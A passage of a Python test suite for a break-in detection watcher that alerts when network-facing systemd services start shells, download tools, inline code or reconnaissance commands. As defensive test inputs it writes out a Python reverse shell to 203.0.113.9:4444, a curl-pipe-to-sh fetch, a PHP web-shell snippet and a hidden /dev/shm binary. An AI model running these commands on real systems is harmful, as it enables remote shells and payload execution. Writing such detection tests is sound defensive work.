        """does this unit answer the network: asked when needed; a yes is kept for 10 s, a no for 2 s only, and a new answer reads the listening sockets anew (a service that has just begun to listen is one); at most 512 of its processes looked at"""
        late = "/system.slice/late.service"
        self.lab.proc(4000, cgroup=late, exe="/usr/local/bin/late", ppid=1)
        self.assertFalse(self.w.net.answers(late))
        self.lab.listen(9300)
        self.lab.proc(4000, fds=["socket:[9300]"])         # it begins to listen
        self.tick(1)
        self.assertFalse(self.w.net.answers(late + "/sub/group"))      # (the answer is the unit's, whatever group asks)
        self.tick(1)
        self.assertTrue(self.w.net.answers(late))          # a no is asked again after 2 s
        self.assertEqual(self.w.net.units[late][1], True)
        self.tick(9)
        seen = self.w.net.units[late][0]
        self.assertTrue(self.w.net.answers(late))          # a yes is kept for 10 s: not asked again
        self.assertEqual(self.w.net.units[late][0], seen)
        # The list of listening sockets itself: another unit was asked a second before this
        # one began to listen. The list of a second ago does not have its socket.
        other, new = "/system.slice/other.service", "/system.slice/new.service"
        self.lab.proc(4100, cgroup=other, exe="/usr/local/bin/other", ppid=1)
        self.assertFalse(self.w.net.answers(other))
        self.lab.proc(4200, cgroup=new, exe="/usr/local/bin/new", ppid=1)
        self.lab.listen(9400)
        self.lab.proc(4200, fds=["socket:[9400]"])
        self.tick(1)
        self.assertTrue(self.w.net.answers(new))
        big = "/system.slice/big.service"
        self.lab.write("/sys/fs/cgroup" + big + "/cgroup.procs", "".join("%d\n" % n for n in range(5000, 5600)))
        self.lab.proc(5599, cgroup=big, exe="/usr/sbin/nginx", ppid=1)
        self.assertEqual(self.w.net.members(big), list(range(5000, 5512)))
        self.assertFalse(self.w.net.answers(big))
        self.assertEqual(mod.UNIT_PROCS, 512)
        # a process in no unit at all, and one in a unit without a process that listens
        self.assertFalse(self.w.net.answers(""))
        self.assertFalse(self.w.net.answers("/system.slice"))
        self.assertFalse(self.w.net.answers("/init.scope/x"))

    def test_ssh_is_not_a_network_service_here(self):
        """ssh.service and sshd.service: their shells are logins, and login alerts cover those"""
        for n, unit in enumerate(("ssh.service", "sshd.service")):
            self.lab.listen(22 + n, port=22)
            self.lab.proc(700 + 10 * n, cgroup="/system.slice/" + unit, exe="/usr/sbin/sshd", ppid=1, fds=["socket:[%d]" % (22 + n)])
            self.ran(701 + 10 * n, 700 + 10 * n, "/usr/bin/bash", ["-bash"], cgroup="/system.slice/" + unit)
            self.ran(702 + 10 * n, 701 + 10 * n, "/usr/bin/scp", ["scp", "-t", "/tmp"], cgroup="/system.slice/" + unit)
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(sorted(self.known()["units"]["ssh.service"]), ["/usr/bin/bash", "/usr/bin/scp"])

    def test_what_systemd_starts_is_judged_like_everything_else(self):
        """a unit's own commands are judged too: "its parent is process 1" proves nothing, a process can make that true for itself"""
        # a command line that process 1 starts for a unit that listens (ExecReload=/bin/sh -c ..., or an
        # intruder's process that let its parent end): the sign, once
        self.ran(810, 1, "/usr/bin/bash", ["bash", "-c", "id"])
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        lines = got[0].split("\n")
        self.assertEqual((lines[0], lines[2]), ("The service web.service started a command line:", "started by: systemd"))
        self.ran(811, 1, "/usr/bin/bash", ["bash", "-c", "id"])
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        # ExecStart=/bin/sh -c "exec node server.js": when the unit starts, nothing of it answers the network
        # yet. Its shell is learned like any program, and is one of that unit's known programs from then on.
        shop = "/system.slice/shop.service"
        self.ran(800, 1, "/usr/bin/dash", ["/bin/sh", "-c", "exec node server.js"], cgroup=shop)
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(list(self.known()["units"]["shop.service"]), ["/usr/bin/dash"])
        self.lab.listen(8800)
        self.lab.proc(800, cgroup=shop, exe="/usr/bin/node", ppid=1, fds=["socket:[8800]"])
        for ev in (("open", 800, "/usr/bin/node"), ("open", 800, LD), ("exec", 800)):
            self.w.feed(ev)
        self.ticks(10)
        self.assertTrue(self.w.net.answers(shop))
        self.shell(801, 800, cgroup=shop)
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        # ... but not its download tool
        self.ran(802, 801, "/usr/bin/wget", ["wget", "-q", "http://203.0.113.9/p"], cgroup=shop)
        self.ticks(2)
        self.assertIn("The service shop.service started a download tool:", self.lab.texts()[0])

    def test_a_start_command_of_the_service_is_kept_apart(self):
        """what systemd starts for a service as root is no sign b, and is known under a name of its own; "its parent is 1" alone is not enough"""
        helper, root, mark = "/usr/lib/systemd/systemd-executor", (0, 0, 0, 0), " (started by systemd)"
        # ExecReload=/bin/sh -c ...: process 1 forks it, and it is root (all four numbers)
        self.lab.proc(810, uids=root)
        self.ran(810, 1, "/usr/bin/dash", ["/bin/sh", "-c", "kill -HUP $MAINPID"])
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(list(self.known()["units"]["web.service"]), ["/usr/bin/dash" + mark])
        # ... which does not make a shell one of the programs the service itself starts (here by a process of
        # the service that is root too: no start command, process 1 did not fork it)
        self.lab.proc(820, uids=root)
        self.shell(820)
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual((got[0].split("\n")[0], got[0].split("\n")[2]), ("The service web.service started a command line:", "started by: node"))
        # the forged case: "my parent is process 1" can be made by anybody, a root process cannot
        for n, (prog, uids) in enumerate((("/usr/bin/bash", (33, 33, 33, 33)), ("/usr/bin/zsh", (0, 0, 33, 0)), ("/usr/bin/ksh", None))):
            self.lab.proc(830 + n, uids=uids)
            self.ran(830 + n, 1, prog, [os.path.basename(prog), "-c", "id"])
        # a unit with User=: systemd's child is root at its fork, and no more when it starts the command
        self.lab.proc(835, cgroup=WEB, exe="/usr/bin/tcsh", argv=["tcsh", "-c", "id"], ppid=1, uids=root)
        self.w.feed(("fork", 1, 835))
        self.lab.proc(835, uids=(33, 33, 33, 33))
        for ev in (("open", 835, "/usr/bin/tcsh"), ("open", 835, LD), ("exec", 835)):
            self.w.feed(ev)
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].count("\n- "), 4)
        self.assertEqual((got[0].split("\n")[0], got[0].split("\n")[5]), ("The service web.service started a command line:", "started by: systemd"))
        # gone when its exec is judged (systemd 255: the helper first, in the unit's group, then the program): what was
        # read when process 1 forked it counts. Root then: a start command. Nothing read then: not one.
        for pid, uids, prog in ((840, root, "/usr/bin/mksh"), (850, None, "/usr/bin/fish")):
            self.lab.proc(pid, uids=uids)
            self.ran(pid, 1, helper, [helper, "--deserialize", "47"])
            self.lab.gone(pid)
            for ev in (("open", pid, prog), ("open", pid, LD), ("exec", pid)):
                self.w.feed(ev)
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], ["The service web.service started a command line:", "- /usr/bin/fish"])
        self.assertIn("/usr/bin/mksh" + mark, self.w.judge.known.units["web.service"])
        self.assertNotIn("/usr/bin/mksh", self.w.judge.known.units["web.service"])
        # sign a is looked at as always, and the pair is the start command's own
        self.lab.proc(860, uids=root)
        self.ran(860, 1, "/tmp/.start/x")
        self.lab.proc(861, uids=root)
        self.ran(861, 1, "/tmp/.start/x")
        self.ran(862, 100, "/tmp/.start/x")
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual((got[0].split("\n")[0], got[0].count("\n- ")), ("The service web.service ran programs from /tmp:", 2))
        self.assertTrue({"/tmp/.start/x", "/tmp/.start/x" + mark} <= set(self.w.judge.known.units["web.service"]))
        # a shell script as start command (php-fpm's socket helper): no sign b; new after the learning time, once
        self.arm()
        for pid in (870, 871):
            self.lab.proc(pid, uids=root)
            self.script(pid, "/usr/lib/php/php-fpm-socket-helper", parent=1)
        self.lab.proc(872, uids=root)
        self.ran(872, 1, "/usr/bin/python3.12", ["python3", "-c", "print(1)"])     # code on the command line: no sign b either
        self.ticks(20)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:4], [
            "The service web.service started programs it never started before:",
            "- " + mod.show_ascii(["/usr/bin/dash", "/usr/lib/php/php-fpm-socket-helper"]),
            "- " + mod.show_ascii(["python3", "-c", "print(1)"]), "started by: systemd"])
        known = self.known()["units"]["web.service"]
        self.assertTrue("/usr/lib/php/php-fpm-socket-helper" + mark in known and "/usr/bin/python3.12" + mark in known)
        self.assertFalse(any(name in known for name in ("/usr/lib/php/php-fpm-socket-helper", "/usr/bin/python3.12",
                                                        "/usr/bin/python3.12 (code on the command line)")))
        self.assertEqual(mod.proc_uids(872), root)
        self.assertEqual((mod.proc_uids(830), mod.proc_uids(832), mod.proc_uids(99999)), ((33, 33, 33, 33), None, None))

    def test_a_start_command_only_in_the_first_minute(self):
        """process 1 forked the service's main process too: when that turns into a shell later, with no fork, it is no start command"""
        self.assertEqual(mod.START_SPAN, 60)
        root, mark = (0, 0, 0, 0), " (started by systemd)"
        for pid, wait, texts in ((880, 60, 0), (881, 61, 1)):
            self.lab.proc(pid, cgroup=WEB, exe="/usr/bin/dash", argv=["sh", "-c", "id"], ppid=1, uids=root)
            self.w.feed(("fork", 1, pid))
            self.ticks(wait)
            for ev in (("open", pid, "/usr/bin/dash"), ("open", pid, LD), ("exec", pid)):
                self.w.feed(ev)
            self.ticks(2)
            got = self.lab.texts()
            self.assertEqual(len(got), texts, got)
            known = self.w.judge.known.units["web.service"]
            self.assertIn("/usr/bin/dash" + mark, known)
            self.assertEqual("/usr/bin/dash" in known, bool(texts))
        self.assertEqual((got[0].split("\n")[0], got[0].split("\n")[2]), ("The service web.service started a command line:", "started by: systemd"))

    def test_a_budget_for_the_descriptors(self):
        """one question reads at most 20000 descriptor links; a unit with more open descriptors than that is taken for one that answers the network"""
        old = mod.FD_BUDGET
        self.addCleanup(setattr, mod, "FD_BUDGET", old)
        self.assertEqual(old, 20000)
        mod.FD_BUDGET = 50
        big, small, late = "/system.slice/big.service", "/system.slice/small.service", "/system.slice/late.service"
        for n in range(3):
            self.lab.proc(6000 + n, cgroup=big, exe="/usr/local/bin/many", ppid=1, fds=["/var/log/x.log"] * 20)
        self.lab.proc(6100, cgroup=small, exe="/usr/local/bin/few", ppid=1, fds=["/var/log/x.log"] * 49)
        self.lab.listen(9400)
        self.lab.proc(6200, cgroup=late, exe="/usr/local/bin/late", ppid=1, fds=["/var/log/x.log"] * 45 + ["socket:[9400]"])
        self.assertFalse(self.w.net.answers(small))
        self.assertTrue(self.w.net.answers(late))
        self.assertEqual(self.w.net.spent, 0)
        self.assertTrue(self.w.net.answers(big))
        self.assertEqual((self.w.net.spent, self.w.status()["counts"]["net_budget"]), (1, 1))
        self.shell(6010, 6000, cgroup=big)
        self.ticks(2)
        self.assertIn("The service big.service started a command line:", self.lab.texts()[0])

    def test_a_shell_that_was_put_in_the_background(self):
        """the shell that started it has ended already: the command line still leads back to the service"""
        self.lab.proc(900, cgroup=WEB, exe="/usr/local/bin/helper", ppid=100)
        self.w.feed(("fork", 100, 900))
        self.w.feed(("fork", 900, 901))
        self.w.feed(("exit", 900))
        self.lab.gone(900)
        self.shell(902, 901, command="nohup /dev/shm/kworker >/dev/null 2>&1 &")
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(got[0].split("\n")[:2], ["The service web.service started a command line:",
                                                 '- sh -c "nohup /dev/shm/kworker >/dev/null 2>&1 &"'])

    def test_a_password_in_the_command_is_not_shown(self):
        """a command that holds a password: the message shows the command without it, and the password is in no file"""
        secret = "S3cretLab99"
        self.shell(200, command="mysql -u shop -p%s -e 'select 1'; curl -u admin:%s https://example.com/api" % (secret, secret))
        self.ran(201, 200, "/usr/bin/curl", ["curl", "-u", "admin:" + secret, "https://example.com/api"])
        self.ran(202, 200, "/tmp/x", ["/tmp/x", "--token", secret, secret])
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual(len(got), 2)
        both = "\n".join(n["text"] + n["short"] for n in got)
        self.assertIn("""- sh -c "mysql -u *** -p*** -e '***'; curl -u *** https://example.com/api\"""", both)
        self.assertIn("- curl -u *** https://example.com/api", both)
        self.assertIn("- /tmp/x --token ***", both)
        self.assertNotIn(secret, both)
        self.assertNotIn("S3cret", both)
        self.w.stop()
        self.assertNotIn(secret.encode(), self.everything_written())
        self.assertNotIn(b"S3cret", self.everything_written())

    def test_program_paths_only(self):
        """show_commands = false: a message shows the program's path and nothing of its command line"""
        self.lab.write("/etc/auto-sec/breakin.conf", "[breakin]\nshow_commands = false\n")
        self.restart()
        self.shell(200, command="id; curl -s http://203.0.113.9/x.sh | sh")
        self.ran(201, 200, "/tmp/x", ["/tmp/x", "-o", "pool.example.com:3333"])
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual([n["text"].split("\n")[1] for n in got], ["- /usr/bin/dash", "- /tmp/x"])
        self.assertTrue(got[0]["short"].endswith(" break-in sign: web.service started dash"))
        self.assertNotIn("203.0.113.9", json.dumps(got))

    def script(self, pid, name, interp="/usr/bin/dash", argv=None, parent=100, cgroup=WEB):
        """A script that is started directly: the kernel opens it, then the program its first line names."""
        self.ran(pid, parent, name, argv or [interp, name], cgroup=cgroup, opens=[name, interp, LD], exe=interp)

    def test_a_script_that_a_shell_runs_is_a_command_line(self):
        """a network service runs /var/www/x.sh directly: what runs it is a shell, so it is "a command line", once for each script"""
        self.script(300, "/var/www/x.sh", argv=["/bin/sh", "/var/www/x.sh", "now"])
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n")[:2], ["The service web.service started a command line:",
                                                         "- " + mod.show_ascii(["/bin/sh", "/var/www/x.sh", "now"])])
        self.assertTrue(got[0]["short"].endswith(" break-in sign: web.service started x.sh"), got[0]["short"])
        self.assertEqual(list(self.known()["units"]["web.service"]), ["/var/www/x.sh"])
        self.script(301, "/var/www/x.sh")                  # the same script again: known
        self.script(302, "/var/www/y.sh", "/usr/bin/bash")  # another one: another pair
        self.script(303, "/srv/app/tool.py", "/usr/bin/python3.12")    # python3 runs it: not a command line, learned
        self.script(304, "/srv/app/x.sh", parent=3, cgroup="/system.slice/cron.service")      # not a network service
        self.ticks(2)
        self.assertEqual([t.split("\n")[1] for t in self.lab.texts()], ["- /usr/bin/bash /var/www/y.sh"])
        self.assertEqual(sorted(self.w.judge.known.units["web.service"]), ["/srv/app/tool.py", "/var/www/x.sh", "/var/www/y.sh"])
        self.assertEqual(list(self.w.judge.known.units["cron.service"]), ["/srv/app/x.sh"])

    def test_code_on_the_command_line(self):
        """python3 -c, perl -e, php -r, node -e and their like: "a command line", a pair of its own next to the same program running a file"""
        self.ran(400, 100, "/usr/bin/python3.12", ["python3", "/srv/app/manage.py", "migrate"])     # every day: learned
        self.ticks(5)
        self.assertEqual(self.lab.notices(), [])
        code = "import socket,os,pty;s=socket.socket();s.connect(('203.0.113.9',4444));pty.spawn('/bin/sh')"
        self.ran(401, 100, "/usr/bin/python3.12", ["python3", "-c", code])
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n")[:2], ["The service web.service started a command line:",
                                                         "- " + mod.show_ascii(["python3", "-c", code])])
        self.assertNotIn("4444", json.dumps(got))          # the code itself is hidden
        self.assertTrue(got[0]["short"].endswith(" break-in sign: web.service started python3"), got[0]["short"])
        self.assertEqual(sorted(self.known()["units"]["web.service"]),
                         ["/usr/bin/python3.12", "/usr/bin/python3.12 (code on the command line)"])
        self.ran(402, 100, "/usr/bin/python3.12", ["python3", "-Ic", "print(1)"])          # the pair is known now
        self.ticks(2)
        self.assertEqual(self.lab.notices(), [])
        # the others, each once
        for n, (prog, argv) in enumerate((
                ("/usr/bin/perl5.38.2", ["perl", "-lane", "print $F[0]"]), ("/usr/bin/ruby3.2", ["ruby", "-e", "puts 1"]),
                ("/usr/bin/php8.3", ["php", "-r", "system($_GET[0]);"]), ("/usr/bin/lua5.4", ["lua", "-e", "os.execute('id')"]),
                ("/usr/bin/nodejs", ["nodejs", "--eval=require('child_process')"]), ("/usr/bin/bun", ["bun", "-p", "1+1"]))):
            self.ran(410 + n, 100, prog, argv)
            self.ran(420 + n, 100, prog, argv)
            self.ticks(2)
            got = self.lab.texts()
            self.assertEqual(len(got), 1, argv)
            self.assertEqual(got[0].split("\n")[0], "The service web.service started a command line:")
            self.assertIn(prog + " (code on the command line)", self.w.judge.known.units["web.service"])
            self.assertNotIn(prog, self.w.judge.known.units["web.service"])
        # code handed to a program that is not on that list, and a module: nothing of this kind
        self.ran(430, 100, "/usr/bin/gawk", ["awk", "BEGIN{print 1}"])
        self.ran(431, 100, "/usr/bin/python3.12", ["python3", "-m", "http.server"])
        self.ticks(2)
        self.assertEqual(self.lab.notices(), [])
        # in a service that does not answer the network it is learned, and new after the learning time
        self.lab.proc(440, cgroup="/system.slice/cron.service", exe="/usr/bin/dash", ppid=3)
        self.ran(441, 440, "/usr/bin/python3.12", ["python3", "/opt/job.py"], cgroup="/system.slice/cron.service")
        self.arm()
        self.ran(442, 440, "/usr/bin/python3.12", ["python3", "-c", "print(1)"], cgroup="/system.slice/cron.service")
        self.ticks(20)
        got = self.lab.notices()
        self.assertEqual([n["text"].split("\n")[0] for n in got], ["The service cron.service started a program it never started before:"])
        self.assertTrue(got[0]["short"].endswith(" new: cron.service started python3"), got[0]["short"])
        # `learned` shows the pair as what it is
        out = json.loads(subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "learned", "--json"],
                                        capture_output=True, text=True, timeout=60).stdout)
        self.assertIn("/usr/bin/python3.12 (code on the command line)",
                      [p for s in out["services"] if s["unit"] == "cron.service" for p in s["programs"]])

    def test_a_decoy_before_a_command_line(self):
        """a failed exec of a known script right before sh -c or python3 -c: the command line still counts as what it is"""
        self.script(500, "/srv/app/start.sh")              # the app's own script: said once, then known
        self.ticks(2)
        self.assertEqual(len(self.lab.notices()), 1)
        for pid, interp, argv in ((501, "/usr/bin/dash", ["sh", "-c", "id; whoami"]),
                                  (502, "/usr/bin/python3.12", ["python3", "-c", "import os"])):
            self.lab.proc(pid, cgroup=WEB, exe=interp, argv=argv, ppid=100)
            for ev in (("fork", 100, pid), ("open", pid, "/srv/app/start.sh"), ("open", pid, interp), ("open", pid, LD), ("exec", pid)):
                self.w.feed(ev)
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:3], ["The service web.service started a command line:",
                                                  '- sh -c "id; whoami"', "- " + mod.show_ascii(["python3", "-c", "import os"])])
        self.assertEqual(sorted(self.w.judge.known.units["web.service"]),
                         ["/srv/app/start.sh", "/usr/bin/dash", "/usr/bin/python3.12 (code on the command line)"])

    def test_a_decoy_before_a_script_of_ones_own(self):
        """a failed exec of a known script, then sh /var/www/up/x.sh: named by the shell, and a sign for a unit that never used a shell"""
        self.lab.write("/srv/app/known.sh", "#!/bin/sh\n", 0o755)
        self.lab.write("/var/www/up/x.sh", "#!/bin/sh\nid\n")
        self.script(600, "/srv/app/known.sh")              # the app's own script, started directly: said once, then known
        self.ticks(2)
        self.assertEqual(len(self.lab.notices()), 1)
        self.script(601, "/srv/app/known.sh")
        self.ticks(2)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(list(self.w.judge.known.units["web.service"]), ["/srv/app/known.sh"])    # never a shell by itself
        # the trick: the same two opens as a start of known.sh, and the shell is told to run another file
        self.lab.proc(602, cgroup=WEB, exe="/usr/bin/dash", argv=["sh", "/var/www/up/x.sh"], ppid=100)
        for ev in (("fork", 100, 602), ("open", 602, "/srv/app/known.sh"), ("open", 602, "/usr/bin/dash"), ("open", 602, LD), ("exec", 602)):
            self.w.feed(ev)
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n")[:2], ["The service web.service started a command line:", "- sh /var/www/up/x.sh"])
        self.assertTrue(got[0]["short"].endswith(" break-in sign: web.service started sh"), got[0]["short"])
        self.assertEqual(sorted(self.w.judge.known.units["web.service"]), ["/srv/app/known.sh", "/usr/bin/dash"])
        self.assertEqual(self.w.tracker.prog_of(602), "/usr/bin/dash")
        # a real start of the script through a link to it is still the script: nothing new
        os.symlink("/srv/app/known.sh", self.lab.path("/srv/app/current.sh"))
        self.script(603, "/srv/app/known.sh", argv=["/bin/sh", "/srv/app/current.sh"])
        self.ticks(2)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.w.tracker.prog_of(603), "/srv/app/known.sh")

    def test_a_decoy_on_a_start_that_is_gone_at_once(self):
        """a failed exec of a known script, then a shell that is gone before its command line can be read: named by the shell, a sign"""
        self.script(600, "/srv/app/known.sh")              # the app's own script, started directly: said once, then known
        self.ticks(2)
        self.assertEqual(len(self.lab.notices()), 1)
        self.assertEqual(list(self.w.judge.known.units["web.service"]), ["/srv/app/known.sh"])
        # the same two opens as a start of known.sh; there is no /proc/610 to ask
        for ev in (("fork", 100, 610), ("open", 610, "/srv/app/known.sh"), ("open", 610, "/usr/bin/dash"), ("open", 610, LD), ("exec", 610)):
            self.w.feed(ev)
        self.assertEqual(self.w.tracker.prog_of(610), "/usr/bin/dash")
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n")[:3], ["The service web.service started a command line:", "- /usr/bin/dash",
                                                          "started by: node"])
        self.assertTrue(got[0]["short"].endswith(" break-in sign: web.service started dash"), got[0]["short"])
        self.assertEqual(sorted(self.w.judge.known.units["web.service"]), ["/srv/app/known.sh", "/usr/bin/dash"])
        self.assertEqual(self.w.status()["counts"]["scripts_unchecked"], 1)
        # after the learning time, in a unit that does not answer the network: the same trick with python3 is "new"
        cron = "/system.slice/cron.service"
        self.lab.proc(700, cgroup=cron, exe="/usr/sbin/cron", ppid=1)
        self.script(701, "/opt/job.py", "/usr/bin/python3.12", parent=700, cgroup=cron)
        self.arm()
        for ev in (("fork", 700, 702), ("open", 702, "/opt/job.py"), ("open", 702, "/usr/bin/python3.12"), ("open", 702, LD), ("exec", 702)):
            self.w.feed(ev)
        self.ticks(30)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], ["The service cron.service started a program it never started before:",
                                                  "- /usr/bin/python3.12"])
        self.assertEqual(self.w.status()["counts"]["scripts_unchecked"], 2)

    def test_every_file_of_ones_own_is_judged(self):
        """whatever name an exec gets: a file in no system folder that the process opened to run it is a program this service started"""
        # a program that brings its own loader (not a system folder): both files are pairs, and the next program is still new
        self.lab.proc(600, cgroup="/system.slice/cron.service", exe="/usr/bin/dash", ppid=3)
        cron = "/system.slice/cron.service"
        self.ran(601, 600, "/opt/app/bin/one", ["one"], cgroup=cron, opens=["/opt/app/bin/one", "/opt/app/lib/ld-linux-x86-64.so.2"])
        self.assertEqual(sorted(self.w.judge.known.units["cron.service"]), ["/opt/app/bin/one", "/opt/app/lib/ld-linux-x86-64.so.2"])
        self.arm()
        self.ran(602, 600, "/opt/app/bin/two", ["two"], cgroup=cron, opens=["/opt/app/bin/two", "/opt/app/lib/ld-linux-x86-64.so.2"])
        # a failed exec of an own file, then a known system program: the own file is said
        self.ran(603, 600, "/usr/bin/dash", ["sh", "-c", "true"], cgroup=cron)
        self.ticks(30)
        self.lab.notices()
        self.ran(604, 600, "/usr/bin/dash", ["sh", "-c", "true"], cgroup=cron, opens=["/var/lib/app/.x", "/usr/bin/dash", LD])
        self.ticks(700)                                    # (a unit's next "something new" waits 10 minutes)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], ["The service cron.service started a program it never started before:",
                                                  "- sh -c true (file: /var/lib/app/.x)"])
        self.assertIn("/opt/app/bin/two", self.w.judge.known.units["cron.service"])
        self.assertIn("/var/lib/app/.x", self.w.judge.known.units["cron.service"])
        # files of the system that failed execs left behind are not programs of the service
        self.ran(605, 600, "/usr/bin/dash", ["sh", "-c", "true"], cgroup=cron, opens=["/usr/bin/nmap", "/usr/sbin/tcpdump", "/usr/bin/dash", LD])
        self.ticks(30)
        self.assertEqual(self.lab.notices(), [])
        self.assertNotIn("/usr/bin/nmap", self.w.judge.known.units["cron.service"])

    def test_servers_that_listen_on_a_socket_file(self):
        """uvicorn, hypercorn, daphne, waitress-serve: app servers by name, also without a TCP socket"""
        self.assertTrue({"uvicorn", "hypercorn", "daphne", "waitress-serve", "gunicorn"} <= mod.SERVERS)
        api = "/system.slice/api.service"
        self.lab.proc(700, cgroup=api, exe="/usr/bin/python3.12", argv=["/usr/bin/python3", "/usr/local/bin/uvicorn", "app:app"], ppid=1)
        for ev in (("fork", 1, 700), ("open", 700, "/usr/local/bin/uvicorn"), ("open", 700, "/usr/bin/python3.12"), ("open", 700, LD),
                   ("exec", 700)):
            self.w.feed(ev)
        self.shell(701, 700, cgroup=api)
        self.ticks(2)
        self.assertEqual([t.split("\n")[0] for t in self.lab.texts()], ["The service api.service started a command line:"])

    def test_an_alert_about_a_service_names_it_for_a_stop_button(self):
        """0.9: an alert about one .service carries a hint for auto_sec's buttons (act=stop_unit, unit); the text stays as it was; systemd-run's units and notes get none"""
        self.shell(200)
        t = self.lab.clock.t
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual([(n["tag"], n.get("act"), n.get("unit")) for n in got], [("exec", "stop_unit", "web.service")])
        self.assertEqual([k for k in ("user", "fp", "ses", "app") if k in got[0]], [])
        self.assertEqual(got[0]["text"].split("\n")[0], "The service web.service started a command line:")
        self.assertEqual(got[0]["ts"], "%d" % t)
        # the file: the hint stands behind ts, and short and text come last, as they always did
        self.assertTrue(mod.write_notice("exec", "one line", "09:00 UTC short", T0, {"act": "stop_unit", "unit": "web.service"}))
        name = os.listdir(self.lab.queue)[0]
        self.assertEqual(self.lab.read("/var/spool/auto-sec/events/" + name),
                         b"v=1\0src=notice\0kind=breakin\0tag=exec\0ts=1795000000\0act=stop_unit\0unit=web.service\0"
                         b"short=09:00 UTC short\0text=one line\0end=1\0")
        self.lab.notices()
        # a value of a hint is cut to printable characters like every other value; an empty one is left out
        self.assertTrue(mod.write_notice("recon", "x", "s", T0, {"act": "not_me", "user": "ro\x00ot\n", "ses": "", "app": None,
                                                                 "other": "never written"}))
        got = self.lab.notices()
        self.assertEqual((got[0]["act"], got[0]["user"], "ses" in got[0], "app" in got[0]), ("not_me", "ro?ot?", False, False))
        # the one name that stands for all of systemd-run's units is no unit a button could stop
        self.assertEqual(mod.stop_hint("web.service"), {"act": "stop_unit", "unit": "web.service"})
        self.assertEqual((mod.stop_hint("run-*.service"), mod.stop_hint("session-7.scope"), mod.stop_hint("")), (None, None, None))
        run = "/system.slice/run-u77.service"
        self.lab.proc(300, cgroup=run, exe="/usr/bin/node", argv=["node", "x.js"], ppid=1, fds=["/dev/null", "socket:[5555]"])
        self.shell(301, 300, cgroup=run)
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual([(n["text"].split("\n")[0], "act" in n, "unit" in n) for n in got],
                         [("The service run-*.service started a command line:", False, False)])
        # a note is no alert: no hint
        self.w.out.put("info", "a note", "short", T0)
        self.assertEqual([k for k in self.lab.notices()[0] if k in ("act", "unit", "user", "fp", "ses", "app")], [])
        # the watcher itself knows of no button and does not act: nothing in it ends a session, blocks
        # an address, sends a signal or makes a keyboard
        with open(PROGRAM, encoding="utf-8") as fh:
            src = fh.read()
        for word in ("terminate-session", "banip", "os.kill", "inline_keyboard", "callback"):
            self.assertNotIn(word, src, word)


class TestSignC(WithWatcher):
    LOOK = (("/usr/bin/id", ["id"]), ("/usr/bin/whoami", ["whoami"]), ("/usr/bin/uname", ["uname", "-a"]),
            ("/usr/bin/cat", ["cat", "/etc/passwd"]), ("/usr/bin/ps", ["ps", "aux"]))

    def setUp(self):
        super().setUp()
        self.shell(150, command="while read c; do $c; done")     # the web app has used a shell before
        self.ticks(2)
        self.lab.texts()

    def look(self, cmds, first=200, parent=150, cgroup=WEB, gap=1):
        for n, (prog, argv) in enumerate(cmds):
            self.ran(first + n, parent, prog, argv, cgroup=cgroup)
            self.tick(gap)

    def test_a_network_service_looks_around(self):
        """5 inspection commands of 4 kinds, 2 of them "who am I", from below a network-facing process: said at once"""
        t = self.lab.clock.t
        self.look(self.LOOK[:4])
        self.assertEqual(self.lab.notices(), [])           # four are not enough
        self.look(self.LOOK[4:], first=210)
        got = self.lab.notices()                           # at once: no two seconds of waiting here
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["tag"], "exec")
        self.assertEqual(got[0]["text"].split("\n"), [
            "The service web.service is looking around:",
            "5 inspection commands in 4 seconds (id, whoami, uname, cat /etc/passwd, ps)",
            "started by: dash",
            "time: " + mod.both_times(t),
            "A network service does not do this by itself. It is what someone does right after a break-in through a hole.",
            "If this was not you, look at the server now."])
        self.assertEqual(got[0]["short"], time.strftime("%H:%M UTC", time.gmtime(t + 4)) + " break-in sign: web.service is looking around")
        self.assertEqual(self.known()["looked"], {"web.service": {"t": t + 4, "kinds": ["id", "whoami", "uname", "cat", "ps"],
                                                                 "by": ["dash"]}})

    def test_a_service_that_looks_around_by_design(self):
        """said once; the same look-around again is silent for good, also after a restart; a new kind of command or a new starter is said, at most once an hour"""
        self.look(self.LOOK)
        self.assertEqual(len(self.lab.notices()), 1)
        # the same commands, started by the same program: never again (this was "once a day" before, every day)
        self.look(self.LOOK * 2, first=300)
        self.ticks(120)
        self.restart(stop=False)
        self.look(self.LOOK, first=350)
        for day in range(3):
            self.tick(86400)
            self.look(self.LOOK, first=400 + 10 * day)
        self.assertEqual(self.lab.notices(), [])
        # a kind of command its messages did not list: said, with all that is looked at now
        self.tick(100)
